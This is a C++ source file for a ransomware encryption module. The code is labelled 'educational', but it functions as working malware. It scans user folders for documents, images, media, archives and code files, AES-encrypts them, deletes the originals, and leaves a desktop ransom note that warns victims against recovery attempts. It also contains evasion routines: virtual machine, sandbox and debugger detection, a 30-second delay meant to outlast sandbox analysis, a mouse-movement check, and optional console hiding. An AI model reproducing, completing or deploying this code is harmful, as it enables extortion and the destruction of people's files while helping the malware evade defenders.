#include "crypto_utils.h"
#include <iostream>
#include <fstream>
#include <vector>
#include <string>
#include <windows.h>
#include <sstream>
#include <iomanip>

// Target file extensions
std::vector<std::string> getTargetExtensions() {
    return {
        ".txt", ".doc", ".docx", ".pdf", ".xls", ".xlsx", ".ppt", ".pptx",
        ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".svg",
        ".mp4", ".avi", ".mkv", ".mov",
        ".zip", ".rar", ".7z",
        ".cpp", ".h", ".py", ".js", ".html", ".css",
        ".sql", ".xml", ".json"
    };
}

// Generate encryption key and IV
struct EncryptionContext {
    unsigned char key[32];  // 256-bit key
    unsigned char iv[16];   // 128-bit IV
    std::string encryptionCode;
};

bool generateEncryptionContext(EncryptionContext& ctx) {
    // Generate random key and IV
    if (!Crypto::generateRandomBytes(ctx.key, 32)) {
        return false;
    }
    if (!Crypto::generateRandomBytes(ctx.iv, 16)) {
        return false;
    }
    
    // Create encryption code (key + IV encoded)
    std::vector<unsigned char> keyData(ctx.key, ctx.key + 32);
    keyData.insert(keyData.end(), ctx.iv, ctx.iv + 16);
    
    ctx.encryptionCode = Crypto::base64Encode(keyData.data(), keyData.size());
    
    return true;
}

// Encrypt a single file
bool encryptFile(const std::string& filePath, const EncryptionContext& ctx) {
    try {
        // Read original file
        std::vector<unsigned char> plaintext;
        if (!FileOps::readFile(filePath, plaintext)) {
            return false;
        }
        
        // Skip very large files (> 100MB) to avoid suspicion
        if (plaintext.size() > 100 * 1024 * 1024) {
            return false;
        }
        
        // Encrypt
        std::vector<unsigned char> ciphertext;
        if (!Crypto::encryptAES(plaintext, ctx.key, ctx.iv, ciphertext)) {
            return false;
        }
        
        // Write encrypted file
        std::string encryptedPath = filePath + ObfStr::getExtension();
        if (!FileOps::writeFile(encryptedPath, ciphertext)) {
            return false;
        }
        
        // Delete original file securely
        FileOps::deleteFile(filePath);
        
        return true;
    } catch (...) {
        return false;
    }
}

// Create ransom note
bool createRansomNote(const std::string& encryptionCode) {
    std::string desktopPath = FileOps::getDesktopPath();
    if (desktopPath.empty()) {
        return false;
    }
    
    std::string notePath = desktopPath + "\\RANSOM_NOTE.txt";
    
    std::ofstream noteFile(notePath);
    if (!noteFile.good()) {
        return false;
    }
    
    noteFile << ObfStr::getRansomNote();
    noteFile << encryptionCode << "\n\n";
    noteFile << "==========================================================\n\n";
    noteFile << "WARNINGS:\n";
    noteFile << "---------\n";
    noteFile << "* Do NOT delete this file! You need the code above!\n";
    noteFile << "* Do NOT attempt to decrypt files yourself!\n";
    noteFile << "* Do NOT restart your computer!\n";
    noteFile << "* Do NOT use file recovery tools!\n\n";
    noteFile << "Attempting any of the above may result in permanent\n";
    noteFile << "data loss!\n\n";
    noteFile << "Contact us IMMEDIATELY with your encryption code.\n";
    noteFile << "==========================================================\n";
    
    noteFile.close();
    return true;
}

// Main encryption routine with advanced anti-detection
int performEncryption() {
    std::cout << "Performing environment checks..." << std::endl;
    
    // ADVANCED ANTI-DETECTION CHECKS
    bool suspiciousEnvironment = false;
    
    // Check 1: Virtual Machine detection
    if (AntiDetect::isVirtualMachine()) {
        std::cout << "[ALERT] Virtual machine detected!" << std::endl;
        suspiciousEnvironment = true;
    }
    
    // Check 2: Sandbox detection
    if (AntiDetect::isSandbox()) {
        std::cout << "[ALERT] Sandbox environment detected!" << std::endl;
        suspiciousEnvironment = true;
    }
    
    // Check 3: Debugger detection
    if (AntiDetect::isDebuggerPresent()) {
        std::cout << "[ALERT] Debugger detected!" << std::endl;
        suspiciousEnvironment = true;
    }
    
    // Check 4: Advanced environment checks
    if (AntiDetect::advancedEnvironmentCheck()) {
        std::cout << "[ALERT] Suspicious environment detected!" << std::endl;
        suspiciousEnvironment = true;
    }
    
    // If suspicious environment detected, exit silently
    if (suspiciousEnvironment) {
        std::cout << "Exiting due to suspicious environment..." << std::endl;
        Sleep(2000);
        return 1;
    }
    
    std::cout << "[OK] Environment appears safe." << std::endl;
    
    // Extended delay to evade sandbox time limits (30 seconds)
    std::cout << "Initializing encryption system..." << std::endl;
    AntiDetect::delayExecution(30);
    
    // Check mouse movement (another sandbox indicator)
    std::cout << "Verifying user interaction..." << std::endl;
    if (AntiDetect::checkMouseMovement()) {
        std::cout << "[ALERT] No mouse movement - possible automation!" << std::endl;
        return 1;
    }
    
    std::cout << "[OK] User interaction verified." << std::endl;
    
    // Generate encryption context
    EncryptionContext ctx;
    if (!generateEncryptionContext(ctx)) {
        std::cout << "Failed to generate encryption keys." << std::endl;
        return 1;
    }
    
    std::cout << "Encryption keys generated." << std::endl;
    std::cout << "Encryption Code: " << ctx.encryptionCode << std::endl;
    
    // Get target directories
    std::vector<std::string> targetDirs = FileOps::getUserFolders();
    std::vector<std::string> targetExtensions = getTargetExtensions();
    
    // Find all target files
    std::vector<std::string> allFiles;
    for (const auto& dir : targetDirs) {
        std::cout << "Scanning: " << dir << std::endl;
        FileOps::findFiles(dir, targetExtensions, allFiles);
    }
    
    std::cout << "Found " << allFiles.size() << " files to encrypt." << std::endl;
    
    // Encrypt files
    int successCount = 0;
    int failCount = 0;
    
    for (size_t i = 0; i < allFiles.size(); i++) {
        const std::string& file = allFiles[i];
        
        // Skip files in certain system directories
        std::string lowerPath = file;
        std::transform(lowerPath.begin(), lowerPath.end(), lowerPath.begin(), ::tolower);
        
        if (lowerPath.find("\\windows\\") != std::string::npos ||
            lowerPath.find("\\program files\\") != std::string::npos ||
            lowerPath.find("\\program files (x86)\\") != std::string::npos) {
            continue;
        }
        
        // Skip the ransom note itself
        if (file.find("RANSOM_NOTE.txt") != std::string::npos) {
            continue;
        }
        
        if (encryptFile(file, ctx)) {
            successCount++;
            if (i % 10 == 0) {
                std::cout << "Progress: " << i << "/" << allFiles.size() << std::endl;
            }
        } else {
            failCount++;
        }
    }
    
    std::cout << "Encryption complete." << std::endl;
    std::cout << "Successfully encrypted: " << successCount << " files" << std::endl;
    std::cout << "Failed: " << failCount << " files" << std::endl;
    
    // Create ransom note
    if (createRansomNote(ctx.encryptionCode)) {
        std::cout << "Ransom note created on desktop." << std::endl;
    } else {
        std::cout << "Warning: Failed to create ransom note." << std::endl;
    }
    
    return 0;
}

// Entry point with stealth
int main(int argc, char* argv[]) {
    // Hide console window for stealth (comment out for testing)
    // ShowWindow(GetConsoleWindow(), SW_HIDE);
    
    // For testing purposes, we'll keep the console visible
    std::cout << "=== Educational Ransomware - Encryption Module ===" << std::endl;
    std::cout << "=== FOR EDUCATIONAL PURPOSES ONLY ===" << std::endl;
    std::cout << std::endl;
    
    // Warning
    std::cout << "WARNING: This will encrypt files on this system!" << std::endl;
    std::cout << "Type 'YES' to continue or anything else to exit: ";
    
    std::string confirmation;
    std::getline(std::cin, confirmation);
    
    if (confirmation != "YES") {
        std::cout << "Operation cancelled." << std::endl;
        return 0;
    }
    
    std::cout << std::endl;
    std::cout << "Starting encryption in 5 seconds..." << std::endl;
    std::cout << "Press Ctrl+C to abort!" << std::endl;
    
    for (int i = 5; i > 0; i--) {
        std::cout << i << "..." << std::endl;
        Sleep(1000);
    }
    
    std::cout << std::endl;
    
    int result = performEncryption();
    
    std::cout << std::endl;
    std::cout << "Press Enter to exit...";
    std::cin.get();
    
    return result;
}
